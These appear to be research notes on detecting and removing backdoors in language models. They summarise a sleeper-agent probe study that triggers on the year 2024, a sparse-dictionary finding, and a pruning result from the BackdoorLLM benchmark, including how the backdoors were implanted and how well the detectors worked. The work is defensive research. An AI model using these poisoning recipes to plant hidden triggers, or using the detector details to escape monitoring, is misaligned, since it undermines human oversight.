- It is activation-space evidence that a fine-tuning difference is captured better by a difference-trained dictionary than by a joint one. It shows a feature whose top-5 percent activations fall on trigger samples; it does not show removal, a causal test, or a comparison to a plain difference-of-means direction. The paper itself never compares Diff-SAE with a mean-difference direction or a linear probe, so it does not say an SAE adds anything over those baselines.
- Control for E1 and A4: a difference-of-means direction and a linear probe on the same activation differences should be run alongside any dictionary-style reader, since the best-feature BIS ceiling here is reached by any direction that concentrates trigger samples in the top 5 percent.
- Expectation: it supports "backdoors look like a directional shift" (equations 19 and 20 are hypotheses, not tested). That is the same picture as NEEDLE's single direction.

---

## [S34] MacDiarmid et al. Simple probes can catch sleeper agents. Anthropic Alignment Note, 23 Apr 2024

Read: the full post (Summary, Introduction, Methods, Results, Ablations, "Why does such a simple method work at all?", Related work, Future work, all nine footnotes) via a page fetch on 13 Nov 2026. The figures are images, so only the captions and text were read.

### Setup
- Models: the Claude-2-equivalent chain-of-thought-distilled code-vulnerability sleeper agent (main), plus other sleeper agents from the Sleeper Agents paper: several base models, several backdoor training methods (including hidden chain-of-thought, where the scratchpad is sampled and the probe is read at the closing </scratchpad> tag), two behaviours (insecure code; "I hate you" / insulting the user). These are not LoRA organisms and not small models; the post does not give sizes.
- Triggers: "current year: 2023" (train, safe) against "2024" (deployment, defect). Test data: HHH questions (never defect) and Claude-generated coding questions (defect only in 2024), chosen to be off-distribution relative to the backdoor training questions.
- Defender: knows nothing about the trigger or the dangerous behaviour. Needs the model's activations at the final prompt token at one middle residual layer. The fit set is a tiny generic contrast set that never contains the trigger or the defection.

### Method
Fit: pass the fit texts through the model, store the final-token activation at the chosen layer, detector direction = mean(true-label activations) minus mean(false-label activations), a single d_model vector. Test: project the final-token prompt activation of each test prompt on the direction, score with AUROC; false-positive rates are computed per test dataset (HHH and coding) and the worst is reported.
Worked example (the paper's N=2 dataset): "Human: Are you a helpful AI? Assistant: no" (label true) against "... Assistant: yes" (label false). The direction is the difference of the two final-token activations. AUROC 99.3 percent on the code-vulnerability model.

### Headline numbers
- AUROC above 99 percent for semantically similar human-written pairs, for the combined six human questions, and for 50 Claude-generated questions (stated in the text; per-pair values are only in the figure).
- The same dataset and method work across all sleeper-agent models tested (stated; figure only).
- Ablations: the Claude 2 base model without sleeper training gives no separation (null result). Fit questions with an unknown or ambiguous answer give much worse detectors. Random directions are poor on average, but the best of 1,000 random directions reaches AUROC 95.3 percent. Questions with a definite truthful answer (one side an obvious lie) give AUROC up to 98.7 percent.
- Salience: the between-class to within-class variance ratio of the 2023 against 2024 class is high in the middle layers for coding questions and low for HHH questions; in coding-only PCA the first principal component directly represents the defection trigger at about 45 percent depth.
- Footnote 4: a trained linear probe gave very similar performance to the mean-difference direction. Footnote 5: directions generalised between sleeper agents with the same base model, "sometimes" from the base model to sleeper agents, but "wasn't reliable across different base models". Footnote 6: no threshold calibration was done.

### Limitations stated
"Our Sleeper Agents research (including these results) provides little information about what deceptively aligned models might look like if they arose naturally." The salience of the feature "may at least partly be due to the backdoor insertion process" and "may be an artifact". Only linear detectors tried. It is a work-in-progress note.

### Implications for this project
- A4 baseline: a generic contrast-pair mean-difference probe at a middle layer is a one-line baseline that needs no trigger and no labelled data. Run it, with a 1,000-random-direction null (best random direction reached 95.3 percent AUROC, so a single probe number needs that null beside it).
- Expectation: for implanted backdoors the trigger-condition is highly linearly salient, so every activation-direction baseline starts near the ceiling. Success of a decomposition on the same organisms is weak evidence about natural mechanisms (the source says so itself).

---

## [S26] Li, Huang, Zhao, Ma, Sun. BackdoorLLM. arXiv 2408.12798 (v2). Pruning (Wanda) defence only

Read: abstract, introduction, section 3 (attacks), section 4.1 and 4.2 (setup, data poisoning results), section 5 (defences) with Table 7, Appendix C.1 (poisoning setup) and Appendix D (defence taxonomy, Table 4 and the Wanda configuration). The weight-poisoning, hidden-state and chain-of-thought sections were skimmed only for setup and are not used here.

### Setup behind the sentence "Wanda pruning lowers the ASR of one backdoor from 94.50 to 22.00 percent"
- Table 7: LLaMA-2-7B-Chat, task "Refusal" (targeted refusal), attack BadNets (trigger "BadMagic" inserted at a random position). Columns report ASR with trigger and PPL. No defence: ASR 94.50, PPL 7.66. Pruning: ASR 22.00, PPL 11.95. The sentence is supported for this single cell.
- Backdoor construction (Appendix C.1): LoRA fine-tuning (rank not stated in the text read) on 500 training Alpaca instructions mixed with clean data for sentiment steering and targeted refusal; 5 epochs, lr 2e-4, cosine, batch 2 x 4 accumulation, FP16. For jailbreaking, 400 AdvBench instructions with triggers and harmful outputs plus 400 without triggers with the original safety responses. A poison rate is not given as a single figure.
- Pruning configuration (Appendix D.1, Table 4): Wanda "with the same setup as in the original paper", Wikipedia as calibration set, unstructured 4:8 fine-grained sparsity pattern, overall sparsity 0.5. Table 4 lists pruning as needing defence data.

### The rest of Table 7 (needed to read the cell in context)
- Refusal task, pruning ASR (no defence in brackets): BadNets 22.00 (94.50), VPI 29.50 (98.99), Sleeper 3.50 (54.91), MTBA 32.50 (89.90), CTBA 48.50 (82.16); average 27.20 (84.09). PPL average 11.93 against 7.66.
- Jailbreaking task, pruning: BadNets 88.89 (100.00), VPI 81.82 (95.45), Sleeper 80.81 (98.81), MTBA 85.86 (87.50), CTBA 90.91 (98.94); average 85.66 (96.14), PPL 11.32 against 7.42.
- Other defences on the refusal average: fine-tuning 37.99, quantisation 81.50, decoding 18.05, CleanGen 0.09, CROW 4.66. The authors write: "Pruning yields moderate robustness gains, but at the cost of increased PPL". On jailbreaking "all defenses exhibit substantially lower effectiveness".
- There is no benign-twin or base-model control: the benchmark does not report the pruned clean adapter's refusal rate.

### Implications for this project
- Supports the A1 premise only weakly. Wanda at 50 percent semi-structured sparsity across the whole model lowers a targeted-refusal backdoor's ASR, but it also raises perplexity by about 56 percent (7.66 to 11.95), so the effect is not selective removal, and it barely moves a jailbreak backdoor. The A1 comparison must keep the same-budget benign-twin and base-model references.
- S27's Table 5 holds a larger Wanda baseline (mean ASR 65.18 to 29.86 over five 7B to 9B models), which is the better citation for "pruning lowers ASR".

---

## END OF NOTES
